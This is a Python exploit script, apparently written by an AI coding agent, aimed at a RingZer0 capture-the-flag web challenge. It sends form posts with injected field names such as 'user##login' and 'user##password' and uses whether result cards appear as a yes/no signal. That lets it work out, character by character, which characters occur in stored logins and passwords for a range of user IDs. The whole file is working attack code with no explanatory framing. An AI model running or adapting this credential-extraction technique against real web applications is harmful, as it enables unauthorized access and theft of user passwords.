#!/usr/bin/env python3
import re
import string
import time
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10356/"
ALPHABET = string.ascii_letters + string.digits + "_-{}!@#$^&*().,:;?/+= "


def post(fields):
    data = {"search": "search"}
    data.update(fields)
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-ctf-cred-enum/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    with urllib.request.urlopen(req, timeout=8) as r:
        return r.read().decode("utf-8", errors="replace")


def has_card_for_id(id_value, field, value):
    text = post({"user##id": str(id_value), field: value})
    names = re.findall(r"<h2>(.*?)</h2>", text, re.S)
    return bool(names), [re.sub(r"<[^>]+>", "", n) for n in names]


def main():
    for row_id in range(2, 22):
        found_login = []
        found_password = []
        for ch in ALPHABET:
            ok, names = has_card_for_id(row_id, "user##login", ch)
            if ok:
                found_login.append((ch, names))
            ok, names = has_card_for_id(row_id, "user##password", ch)
            if ok:
                found_password.append((ch, names))
            time.sleep(0.03)
        print(f"id={row_id} login={found_login} password={found_password}", flush=True)


if __name__ == "__main__":
    main()
